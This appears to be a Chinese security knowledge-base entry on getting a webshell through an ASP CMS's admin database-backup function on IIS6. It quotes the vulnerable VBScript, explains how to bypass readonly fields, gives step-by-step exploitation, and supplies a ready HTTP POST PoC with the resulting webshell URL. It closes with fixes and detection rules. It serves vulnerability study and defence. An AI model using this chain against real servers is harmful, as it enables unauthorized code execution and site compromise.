---
id: web-dotnet-iis-asp-cms-backup-bkfolder-create-asp-dir-iis6-parsing-webshell
title: ASP CMS 后台数据库备份 bkfolder 未过滤：FSO.CreateFolder 建 a.asp 目录 + CopyFile 把上传的图片马备份成 data.mdb，借 IIS6 目录解析执行 ASP Getshell
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-cms-backup-bkfolder-create-asp-dir-iis6-parsing
tags:
- asp
- iis6
- cms
- file-write
- directory-creation
- backup
- webshell
- fso
- directory-parsing
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T15:02:59+08:00'
  notes: 已对照原文与图15核对：Admin_DataBackup.asp 的 backupdata() 中 Dbpath/bkfolder/bkdbname 均来自 request.form，bkfolder 未过滤经 MakeNewsDir 的 FSO.CreateFolder 建目录，CopyFile 将 Dbpath 指向文件复制为 <bkfolder>\<bkdbname>.mdb；POST Dbpath=..%2FUpLoadFile%2F20120112012046769.jpg&bkfolder=a.asp&bkDBname=data 后访问 manage/a.asp/data.mdb 借 IIS6 目录解析执行 ASP，均与原文一致；readonly 输入框可前端绕过与原文一致；原文未贴该 CMS 上传页截图，已把误引的图6（实为另一站点后台）说明修正为原文叙述的 UpLoadFile/时间戳改名。原文为某 ASP 商业 CMS，未给受影响版本，affected_versions 未设；dedup 仅自匹配，相关候选非同链。未验证点：PoC 未执行。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-cms-backup-bkfolder-create-asp-dir-iis6-parsing-webshell/
draft: false
kb_aliases:
- 某 ASP CMS 数据库备份 Getshell
- bkfolder 未过滤 建目录
- MakeNewsDir 任意目录
- a.asp 目录 data.mdb
- IIS6 目录解析 图片马
- 备份数据库 CreateFolder
- readonly 输入框 绕过 备份 getshell
---

## 一句话结论

某 ASP CMS 后台"数据库备份"的 `backupdata()` 把 `bkfolder`（隐藏字段，默认 `Databackup`）未经任何过滤交给 `FSO.CreateFolder` 建目录、再 `CopyFile` 把 `Dbpath` 指向的任意存在文件复制成 `<bkfolder>\<bkdbname>.mdb`；先在后台图片上传处放一个含 ASP 一句话的图片马，再提交 `Dbpath=../UpLoadFile/xxx.jpg&bkfolder=a.asp&bkDBname=data`，得到 `manage/a.asp/data.mdb`，借 IIS6"目录名以 .asp 结尾则目录内任意文件按 ASP 解析"直接执行，拿到 webshell。

## 原理

- **漏洞源码**（`Admin_DataBackup.asp` 65–83 行，`?action=Backup` → `backupdata()`，原文节选）：

  ```vb
  Dbpath=request.form("Dbpath")
  Dbpath=server.mappath(Dbpath)
  bkfolder=request.form("bkfolder")
  bkdbname=request.form("bkdbname")
  Set Fso=server.createobject("scripting.filesystemobject")
  if fso.fileexists(dbpath) then
    If CheckDir(bkfolder) = True Then
      fso.copyfile dbpath,bkfolder& "\"& bkdbname & ".mdb"
    else
      MakeNewsDir bkfolder
      fso.copyfile dbpath,bkfolder& "\"& bkdbname & ".mdb"
    end if
    response.write "...备份数据库成功..." & bkfolder & "\" & bkdbname & ".mdb"
    response.write "<a href='Databackup\" & bkdbname & ".mdb' ...>下载...</a>"
  Else
    response.write "找不到您所需要备份的文件。"
  End If
  ```

  `MakeNewsDir(foldername)` 直接 `Set f = fso1.CreateFolder(foldername)`。`bkfolder` 来自表单隐藏字段（页面默认 `Databackup`），全程无过滤。
- **客户端限制可绕**：页面把"当前数据库路径""备份数据库名称"做成 `readonly` 输入框，但只是前端限制——保存页面去掉 `readonly`，或用拦截工具/Burp 改包即可提交任意 `Dbpath`/`bkfolder`/`bkdbname`。
- **利用链**：后台图片上传（原文该 CMS 后台的上传会严格检查后缀并按时间格式重命名，上传目录为 `UpLoadFile`；原文未贴该 CMS 上传页截图，图 6 为另一站点后台）传一张内容夹带 `<% ... %>` 一句话的 jpg；备份时 `Dbpath` 指向该图片（如 `../UpLoadFile/20120112012046769.jpg`），`bkfolder=a.asp`（不存在→`CreateFolder` 建目录），`bkdbname=data`。FSO 把 jpg 原样拷成 `manage/a.asp/data.mdb`（扩展名固定 `.mdb`，不看源文件类型）。
- **IIS6 目录解析**：URL 路径中某目录以 `.asp` 结尾时，IIS6 把该目录内任意扩展名的文件按 ASP 解析，因此 `manage/a.asp/data.mdb` 被当 ASP 执行（图片二进制先输出，`<% %>` 里代码执行），菜刀即可连接。
- 原文此前试过 `a.asp;a.jpg` 一类分号后缀（IIS6 分号截断），不可执行，怀疑被防火墙拦；换成本文的目录解析链才成功（图 15 为备份页，展示数据库路径 `../Database/#Data23%base#.asa`）。

## 触发条件

- 目标为含该备份功能的 ASP CMS（原文为某老式 ASP 商业 CMS），能登录后台（原文带 `Scms_VerifyCode` 验证码 Cookie）。
- 服务器为 IIS6（Windows 2003 共享虚拟主机），且 FSO 可用（备份页提示"需要FSO权限"）。
- 后台存在可上传图片的位置（图片马），且 `Dbpath` 用相对路径能指到它。
- `bkfolder`/`bkdbname` 未过滤，`CreateFolder`/`CopyFile` 无路径限制。

## 利用步骤

1. 登录后台，在图片/附件上传处上传夹带 ASP 一句话木马的 jpg，记下相对路径（原文 `../UpLoadFile/20120112012046769.jpg`）。
2. 打开后台"数据备份"（`Admin_DataBackup.asp?action=Backup`），保存页面并去掉"当前数据库路径/备份数据库名称"的 `readonly`，或直接抓包改参数。
3. 提交 `Dbpath=../UpLoadFile/xxx.jpg&bkfolder=a.asp&bkdbname=data`（`bkfolder` 填任意想创建的 `.asp` 结尾目录名）。
4. 备份成功回显 `a.asp\data.mdb`；访问 `http://<target>/manage/a.asp/data.mdb`，IIS6 按目录名解析为 ASP → 一句话执行。
5. 菜刀等客户端连接该 URL 即 webshell；收尾可改名/删除目录与图片马。

## PoC

```http
POST /manage/Admin_DataBackup.asp?action=Backup HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: ASPSESSIONID=<...>; Scms_VerifyCode=<验证码>

DBpath=..%2FUpLoadFile%2F20120112012046769.jpg&bkfolder=a.asp&bkDBName=data
```

备份后访问：

```text
http://<target>/manage/a.asp/data.mdb
```

## 变体与关联

- 同类"IIS6 目录解析"机制：[[web-generic-file-upload-iis6-directory-asp-name-parsing]]；pathinfo 类解析对照：[[web-generic-file-upload-php-cgi-pathinfo-jpg-php-parsing]]。
- 同备份功能的其他用法：`Dbpath` 为任意存在文件 + `bkfolder` 为可写目录 → 任意文件写到 `.mdb`；`bkfolder` 可建任意目录（`MakeNewsDir`）。
- 变体：`bkdbname`/`bkfolder` 亦可带 `..\` 写其它路径（原文未展开）。
- 边界：IIS7+ 默认无目录名解析；FSO/COM 被禁、`bkfolder` 有白名单、或 `fso.fileexists(dbpath)` 为假时失效。

## 检测与防御

- 修复：`bkfolder`/`bkdbname` 白名单（仅字母数字，不允许 `/` `\` `;` `.`），并把最终路径 `realpath` 限定在备份目录内；禁止把用户输入当目录名创建。
- 架构：升级/撤离 IIS6（IIS7+ 无目录名解析）；Web 进程最小权限；上传目录禁止执行。
- 检测：`Admin_DataBackup.asp` 请求里 `bkfolder` 含 `.asp`、`/`、`\`；`manage/` 下出现 `*.asp` 目录；`UploadFile` 下的图片被复制为 `.mdb` 并被 Web 访问。
- 响应：删除 `*.asp` 目录与 `.mdb` 站点文件，排查同批上传的图片马，轮换后台口令。
